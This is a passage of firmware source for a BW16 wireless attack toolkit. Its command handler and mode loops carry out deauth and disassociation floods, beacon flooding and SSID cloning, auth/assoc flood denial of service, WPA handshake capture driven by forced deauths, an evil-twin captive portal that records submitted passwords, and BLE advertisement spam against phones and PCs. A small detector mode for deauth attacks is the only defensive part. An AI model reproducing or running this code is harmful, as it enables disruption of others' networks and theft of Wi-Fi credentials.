    } else if (cmd == "detect") {
        if (restLower == "summary") {
            if (g_detectStatsCount == 0) {
                sendLine("[*] No suspected AP attacks recorded yet.");
            } else {
                sendLine("=== Suspected Attacked APs ===");
                char mStr[18];
                for (uint8_t i = 0; i < g_detectStatsCount; i++) {
                    formatMac(g_detectStats[i].bssid, mStr);
                    sendLine("  [" + String(i + 1) + "] BSSID=" + String(mStr) +
                             " CH=" + String(g_detectStats[i].ch) +
                             " FRAMES=" + String((unsigned long)g_detectStats[i].count));
                }
            }
            return;
        }
        stopAllModes(true);
        parseBandOrChannel(restLower, g_bandMode, g_fixedChannel);
        g_detectHead = g_detectTail = 0;
        g_detectStatsCount = 0;
        g_sweepIdx = 0;
        g_lastTickMs = millis();
        g_mode = MODE_DETECT;
        if (g_fixedChannel > 0) {
            g_currentDetectCh = (uint8_t)g_fixedChannel;
            wext_set_channel(WLAN0_NAME, g_fixedChannel);
        }
        startPromisc();
        sendLine("[*] Deauth/Disassoc detector started.");
    } else if (cmd == "deauth" || cmd == "disassoc") {
        if (g_selectedCount == 0) {
            sendLine("[!] Select at least one target first ('select 1').");
            return;
        }
        stopAllModes(true);
        g_deauthReason = (cmd == "disassoc") ? 0x08 : 0x06;
        int sp2 = restLower.indexOf(' ');
        if (sp2 > 0) {
            int r = restLower.substring(sp2 + 1).toInt();
            if (r > 0) g_deauthReason = (uint16_t)r;
        }
        g_mode = (cmd == "disassoc") ? MODE_DISASSOC : MODE_DEAUTH;
        g_lastTickMs = 0;
        sendLine(String("[*] ") + (cmd == "disassoc" ? "Disassoc" : "Deauth") +
                 " test started on " + String(g_selectedCount) + " target(s).");
    } else if (cmd == "beacon") {
        stopAllModes(true);
        int sp2 = rest.indexOf(' ');
        String sub = (sp2 < 0) ? restLower : rest.substring(0, sp2);
        sub.toLowerCase();
        String subArg = (sp2 < 0) ? "" : rest.substring(sp2 + 1);
        subArg.trim();
        String subArgLower = subArg;
        subArgLower.toLowerCase();

        if (sub == "random") {
            parseBandOrChannel(subArgLower, g_bandMode, g_fixedChannel);
            g_mode = MODE_BEACON_RANDOM;
            sendLine("[*] Random Beacon flood started.");
        } else if (sub == "clone") {
            if (g_selectedCount == 0) { sendLine("[!] Select target(s) first."); return; }
            parseBandOrChannel(subArgLower, g_bandMode, g_fixedChannel);
            g_mode = MODE_BEACON_CLONE;
            sendLine("[*] Clone Beacon started.");
        } else if (sub == "custom") {
            int sp3 = subArg.lastIndexOf(' ');
            String ssidPart = subArg;
            g_fixedChannel = 1;
            if (sp3 > 0) {
                int maybeCh = subArg.substring(sp3 + 1).toInt();
                if (maybeCh >= 1 && maybeCh <= 165) {
                    g_fixedChannel = maybeCh;
                    ssidPart = subArg.substring(0, sp3);
                    ssidPart.trim();
                }
            }
            if (ssidPart.length() == 0) ssidPart = "BW16-Custom";
            strncpy(g_customSsid, ssidPart.c_str(), 32);
            g_customSsid[32] = '\0';
            g_mode = MODE_BEACON_CUSTOM;
            sendLine(String("[*] Custom Beacon started: \"") + g_customSsid + "\" CH=" + String(g_fixedChannel));
        } else {
            sendLine("[?] Usage: beacon random|clone|custom <ssid> [ch]");
        }
    } else if (cmd == "interfere") {
        if (g_selectedCount == 0) { sendLine("[!] Select target(s) first."); return; }
        stopAllModes(true);
        g_mode = MODE_INTERFERE;
        sendLine("[*] Channel Interference started.");
    } else if (cmd == "bbh") {
        if (g_selectedCount == 0) { sendLine("[!] Select target(s) first."); return; }
        stopAllModes(true);
        g_mode = MODE_BBH;
        sendLine("[*] Broadcast Blackhole test started.");
    } else if (cmd == "dos") {
        if (g_selectedCount == 0) { sendLine("[!] Select target(s) first."); return; }
        stopAllModes(true);
        g_mode = MODE_DOS;
        sendLine("[*] AP Auth/Assoc flood test started.");
    } else if (cmd == "capture") {
        if (restLower.startsWith("start")) {
            if (g_selectedCount == 0) { sendLine("[!] Select a target AP first."); return; }
            stopAllModes(true);
            ApRecord& ap = g_aps[g_selectedIdx[0]];
            hsReset(ap.bssid, ap.channel, ap.ssid);
            g_hs.active = true;
            g_hs.lastDeauthMs = millis();
            if (restLower.indexOf("passive") >= 0) g_captureMode = 1;
            else if (restLower.indexOf("high") >= 0) g_captureMode = 2;
            else g_captureMode = 0;
            g_mode = MODE_CAPTURE;
            wext_set_channel(WLAN0_NAME, ap.channel);
            startPromisc();
            sendLine(String("[*] Handshake capture started on ") + ap.ssid + " (CH=" + String(ap.channel) + ")");
        } else if (restLower == "status") {
            char buf[96];
            snprintf(buf, sizeof(buf), "[CAP] M1=%d M2=%d M3=%d M4=%d CLIENTS=%d COMPLETE=%d",
                     g_hs.hasM1, g_hs.hasM2, g_hs.hasM3, g_hs.hasM4, g_hs.clientCount, g_hs.completed);
            sendLine(String(buf));
        } else if (restLower == "dump") {
            sendLine("[CAP_DUMP_BEGIN]");
            if (g_hs.hasBeacon && g_hs.beaconFrame.length > 0) {
                String bhex = "[PCAP_FRAME] BEACON ";
                char hx[3];
                for (uint16_t b = 0; b < g_hs.beaconFrame.length; b++) {
                    snprintf(hx, sizeof(hx), "%02X", g_hs.beaconFrame.data[b]);
                    bhex += hx;
                }
                sendLine(bhex);
            }
            for (int i = 0; i < HS_MAX_FRAMES; i++) {
                if (g_hs.frames[i].length == 0) continue;
                String hex = "[PCAP_FRAME] M" + String(i + 1) + " ";
                char hx[3];
                for (uint16_t b = 0; b < g_hs.frames[i].length; b++) {
                    snprintf(hx, sizeof(hx), "%02X", g_hs.frames[i].data[b]);
                    hex += hx;
                }
                sendLine(hex);
            }
            sendLine("[CAP_DUMP_END]");
        } else {
            sendLine("[?] Usage: capture start [active|passive|high] | capture status | capture dump");
        }
    } else if (cmd == "portal") {
        if (restLower.startsWith("start")) {
            stopAllModes(true);
            String args = rest.substring(5);
            args.trim();
            uint8_t style = 1;
            if (args.length() >= 1 && (args[0] == '1' || args[0] == '2' || args[0] == '3') &&
                (args.length() == 1 || args[1] == ' ')) {
                style = (uint8_t)(args[0] - '0');
                args = args.substring(1);
                args.trim();
            }
            String ssid = "";
            int ch = 1;
            if (args.length() > 0) {
                int sp2 = args.lastIndexOf(' ');
                if (sp2 > 0 && args.substring(sp2 + 1).toInt() > 0) {
                    ch = args.substring(sp2 + 1).toInt();
                    ssid = args.substring(0, sp2);
                    ssid.trim();
                } else {
                    ssid = args;
                }
            }
            if (ssid.length() == 0 && g_selectedCount > 0) {
                ssid = g_aps[g_selectedIdx[0]].ssid;
                ch = g_aps[g_selectedIdx[0]].channel;
                if (ch > 14) ch = 1;
            }
            if (ssid.length() == 0) ssid = "BW16-Portal";
            startPortal(ssid.c_str(), ch, style);
        } else if (restLower == "passwords") {
            if (g_portalLogCount == 0) {
                sendLine("[*] No portal submissions recorded.");
            } else {
                sendLine("=== Portal Submissions ===");
                for (uint8_t i = 0; i < g_portalLogCount; i++) {
                    sendLine("  [" + String(i + 1) + "] " + g_portalLogs[i]);
                }
            }
        } else if (restLower == "stop") {
            stopAllModes();
        } else {
            sendLine("[?] Usage: portal start [style:1-3] [ssid] [ch] | portal passwords | portal stop");
        }
    } else if (cmd == "webui") {
        if (restLower == "start") {
            stopAllModes(true);
            startWebUI();
        } else if (restLower == "stop") {
            stopAllModes();
        } else {
            sendLine("[?] Usage: webui start | webui stop");
        }
    } else if (cmd == "ble") {
        if (restLower == "stop") {
            if (g_mode == MODE_BLE_SPAM) g_mode = MODE_IDLE;
            restoreBleUartAdv();
            sendLine("[*] BLE UART advertisement restored.");
        } else if (restLower.startsWith("beacon ")) {
            String bname = rest.substring(7);
            bname.trim();
            if (bname.length() == 0) bname = "BW16-Beacon";
            BLE.configAdvert()->stopAdv();
            advData.clear();
            advData.addFlags(GAP_ADTYPE_FLAGS_GENERAL | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
            advData.addCompleteName(bname.c_str());
            BLE.configAdvert()->setAdvData(advData);
            BLE.configAdvert()->startAdv();
            g_bleAdvModified = true;
            sendLine("[*] BLE Beacon advertising: " + bname);
        } else if (restLower.startsWith("spam")) {
            stopAllModes(true);
            if (restLower.indexOf("apple") >= 0) g_bleSpamType = BLE_SPAM_APPLE;
            else if (restLower.indexOf("android") >= 0) g_bleSpamType = BLE_SPAM_ANDROID;
            else if (restLower.indexOf("win") >= 0) g_bleSpamType = BLE_SPAM_WIN;
            else if (restLower.indexOf("samsung") >= 0) g_bleSpamType = BLE_SPAM_SAMSUNG;
            else g_bleSpamType = BLE_SPAM_ALL;
            g_mode = MODE_BLE_SPAM;
            g_lastTickMs = 0;
            sendLine("[*] BLE advertisement test started.");
        } else {
            sendLine("[?] Usage: ble beacon <name> | ble spam <all|apple|android|win> | ble stop");
        }
    } else {
        sendLine("[?] Unknown command: " + rawCmd + " (type 'help')");
    }
}

// ---------------------------------------------------------------------------
// Active Mode Tickers (Non-blocking in loop)
// ---------------------------------------------------------------------------
void tickActiveMode() {
    uint32_t now = millis();

    switch (g_mode) {
        case MODE_MONITOR: {
            if (now - g_lastTickMs >= 1000) {
                int ch = g_fixedChannel;
                if (ch <= 0) {
                    while (!isChannelAllowed(ALL_CHANNELS[g_sweepIdx], g_bandMode)) {
                        g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
                    }
                    ch = ALL_CHANNELS[g_sweepIdx];
                }
                char buf[96];
                snprintf(buf, sizeof(buf), "[MON] CH=%d PKTS=%lu MGMT=%lu DATA=%lu CTRL=%lu DEAUTH=%lu",
                         ch, (unsigned long)g_monTotalPkts, (unsigned long)g_monMgmtPkts,
                         (unsigned long)g_monDataPkts, (unsigned long)g_monCtrlPkts,
                         (unsigned long)g_monDeauthPkts);
                sendLine(String(buf));
                g_monTotalPkts = g_monMgmtPkts = g_monDataPkts = g_monCtrlPkts = g_monDeauthPkts = 0;
                if (g_fixedChannel <= 0) {
                    g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
                    while (!isChannelAllowed(ALL_CHANNELS[g_sweepIdx], g_bandMode)) {
                        g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
                    }
                    wext_set_channel(WLAN0_NAME, ALL_CHANNELS[g_sweepIdx]);
                }
                g_lastTickMs = now;
            }
            break;
        }

        case MODE_DETECT: {
            while (g_detectTail != g_detectHead) {
                volatile DetectAlert& a = g_detectQueue[g_detectTail];
                uint8_t src[6], dst[6], bssid[6];
                for (int i = 0; i < 6; i++) { src[i] = a.src[i]; dst[i] = a.dst[i]; bssid[i] = a.bssid[i]; }
                // Track suspected attacked APs
                bool foundStat = false;
                for (uint8_t s = 0; s < g_detectStatsCount; s++) {
                    if (memcmp(g_detectStats[s].bssid, bssid, 6) == 0) {
                        g_detectStats[s].count++;
                        g_detectStats[s].ch = a.ch;
                        foundStat = true;
                        break;
                    }
                }
                if (!foundStat && g_detectStatsCount < MAX_DETECT_STATS) {
                    memcpy(g_detectStats[g_detectStatsCount].bssid, bssid, 6);
                    g_detectStats[g_detectStatsCount].ch = a.ch;
                    g_detectStats[g_detectStatsCount].count = 1;
                    g_detectStatsCount++;
                }
                char sMac[18], dMac[18], bMac[18];
                formatMac(src, sMac);
                formatMac(dst, dMac);
                formatMac(bssid, bMac);
                char buf[140];
                snprintf(buf, sizeof(buf), "[DETECT] TYPE=%s CH=%d SRC=%s DST=%s BSSID=%s REASON=%u",
                         a.isDeauth ? "DEAUTH" : "DISASSOC", a.ch, sMac, dMac, bMac, a.reason);
                sendLine(String(buf));
                g_detectTail = (g_detectTail + 1) % MAX_DETECT_QUEUE;
            }
            if (g_fixedChannel <= 0 && (now - g_lastTickMs >= 400)) {
                g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
                while (!isChannelAllowed(ALL_CHANNELS[g_sweepIdx], g_bandMode)) {
                    g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
                }
                g_currentDetectCh = (uint8_t)ALL_CHANNELS[g_sweepIdx];
                wext_set_channel(WLAN0_NAME, g_currentDetectCh);
                g_lastTickMs = now;
            }
            break;
        }

        case MODE_DEAUTH:
        case MODE_DISASSOC: {
            if (now - g_lastTickMs >= 100) {
                for (int i = 0; i < g_selectedCount; i++) {
                    ApRecord& ap = g_aps[g_selectedIdx[i]];
                    wext_set_channel(WLAN0_NAME, ap.channel);
                    if (g_mode == MODE_DISASSOC) {
                        wifi_tx_broadcast_disassoc(ap.bssid, g_deauthReason, 5, 200);
                    } else {
                        wifi_tx_broadcast_deauth(ap.bssid, g_deauthReason, 5, 200);
                    }
                }
                g_lastTickMs = now;
            }
            break;
        }

        case MODE_BEACON_RANDOM: {
            uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            uint8_t mac[6];
            char ssid[16];
            char lastSsid[16] = "";
            while (!isChannelAllowed(ALL_CHANNELS[g_sweepIdx], g_bandMode)) {
                g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
            }
            int ch = ALL_CHANNELS[g_sweepIdx];
            wext_set_channel(WLAN0_NAME, ch);
            for (int i = 0; i < 6; i++) {
                randomMac(mac);
                snprintf(ssid, sizeof(ssid), "TestNet_%04lX", (unsigned long)random(0, 0xFFFF));
                wifi_tx_beacon_frame(mac, broadcast, ssid);
                if (i == 0) strncpy(lastSsid, ssid, sizeof(lastSsid) - 1);
            }
            if (now - g_lastTickMs >= 1500) {
                sendLine(String("[BEACON] MODE=RANDOM CH=") + String(ch) + " SSID=" + String(lastSsid) + " (+5/round)");
                g_lastTickMs = now;
            }
            g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
            break;
        }

        case MODE_BEACON_CLONE: {
            uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            uint8_t mac[6];
            for (int i = 0; i < g_selectedCount; i++) {
                ApRecord& ap = g_aps[g_selectedIdx[i]];
                wext_set_channel(WLAN0_NAME, ap.channel);
                for (int k = 0; k < 3; k++) {
                    randomMac(mac);
                    wifi_tx_beacon_frame(mac, broadcast, ap.ssid);
                }
            }
            if (now - g_lastTickMs >= 1500 && g_selectedCount > 0) {
                sendLine(String("[BEACON] MODE=CLONE CH=") + String(g_aps[g_selectedIdx[0]].channel) +
                         " SSID=" + String(g_aps[g_selectedIdx[0]].ssid));
                g_lastTickMs = now;
            }
            delay(20);
            break;
        }

        case MODE_BEACON_CUSTOM: {
            uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            uint8_t mac[6];
            wext_set_channel(WLAN0_NAME, g_fixedChannel);
            randomMac(mac);
            wifi_tx_beacon_frame(mac, broadcast, g_customSsid);
            if (now - g_lastTickMs >= 1500) {
                sendLine(String("[BEACON] MODE=CUSTOM CH=") + String(g_fixedChannel) + " SSID=" + String(g_customSsid));
                g_lastTickMs = now;
            }
            delay(20);
            break;
        }

        case MODE_INTERFERE: {
            uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            int ch = ALL_CHANNELS[g_sweepIdx];
            wext_set_channel(WLAN0_NAME, ch);
            for (int i = 0; i < g_selectedCount; i++) {
                ApRecord& ap = g_aps[g_selectedIdx[i]];
                wifi_tx_beacon_frame(ap.bssid, broadcast, ap.ssid);
                wifi_tx_probe_resp_frame(ap.bssid, broadcast, ap.ssid);
            }
            g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
            break;
        }

        case MODE_BBH: {
            uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            int ch = ALL_CHANNELS[g_sweepIdx];
            wext_set_channel(WLAN0_NAME, ch);
            for (int i = 0; i < g_selectedCount; i++) {
                ApRecord& ap = g_aps[g_selectedIdx[i]];
                wifi_tx_beacon_frame(ap.bssid, broadcast, "[BBH-Tampered]");
                wifi_tx_probe_resp_frame(ap.bssid, broadcast, "[BBH-Tampered]");
            }
            g_sweepIdx = (g_sweepIdx + 1) % ALL_CHANNELS_COUNT;
            break;
        }

        case MODE_DOS: {
            uint8_t staMac[6];
            for (int i = 0; i < g_selectedCount; i++) {
                ApRecord& ap = g_aps[g_selectedIdx[i]];
                wext_set_channel(WLAN0_NAME, ap.channel);
                for (int k = 0; k < 5; k++) {
                    randomMac(staMac);
                    wifi_tx_auth_req(staMac, ap.bssid);
                    wifi_tx_assoc_req(staMac, ap.bssid, ap.ssid);
                }
            }
            delay(10);
            break;
        }

        case MODE_CAPTURE: {
            uint32_t interval = (g_captureMode == 2) ? 1500 : 4000;
            if (g_captureMode != 1 && !g_hs.completed && (now - g_hs.lastDeauthMs >= interval)) {
                wifi_tx_broadcast_deauth(g_hs.targetBssid, 0x06, (g_captureMode == 2) ? 6 : 3, 300);
                g_hs.lastDeauthMs = now;
            }
            if (now - g_lastTickMs >= 1500) {
                char buf[96];
                snprintf(buf, sizeof(buf), "[CAP] M1=%d M2=%d M3=%d M4=%d CLIENTS=%d COMPLETE=%d",
                         g_hs.hasM1, g_hs.hasM2, g_hs.hasM3, g_hs.hasM4, g_hs.clientCount, g_hs.completed);
                sendLine(String(buf));
                g_lastTickMs = now;
            }
            break;
        }

        case MODE_PORTAL:
        case MODE_WEBUI: {
            handlePortalClients();
            break;
        }

        case MODE_BLE_SPAM: {
            if (now - g_lastTickMs >= 350) {
                broadcastBleSpamStep();
                g_lastTickMs = now;
            }
            break;
        }

        case MODE_IDLE:
        default:
            break;
    }
}

// ---------------------------------------------------------------------------
// Setup & Main Loop
// ---------------------------------------------------------------------------
void setup() {
    Serial.begin(115200);
    delay(300);
    randomSeed(micros());

    WiFi.status();
    setupBleUart();

    sendLine("");
    sendLine("BW16 2.4G/5G Wireless Toolkit Ready! (USB 115200 + BLE: " BLE_DEV_NAME ")");
    printHelp();
}

void loop() {
    while (Serial.available()) {
        char c = (char)Serial.read();
        if (c == '\r' || c == '\n') {
            if (g_serialBuf.length() > 0) {
                String cmd = g_serialBuf;
                g_serialBuf = "";
                handleCommand(cmd);
            }
        } else {
            g_serialBuf += c;
        }
    }

    if (g_bleCmdQueue.length() > 0) {
        int nlIdx = g_bleCmdQueue.indexOf('\n');
        if (nlIdx >= 0) {
            String cmd = g_bleCmdQueue.substring(0, nlIdx);
            g_bleCmdQueue = g_bleCmdQueue.substring(nlIdx + 1);
            handleCommand(cmd);
        }
    }

    tickActiveMode();

    if (g_autoScan && g_mode == MODE_IDLE && (millis() - g_lastAutoMs >= AUTO_SCAN_INTERVAL_MS)) {
        g_lastAutoMs = millis();
        runWifiScan(0);
    }

    delay(5);
}
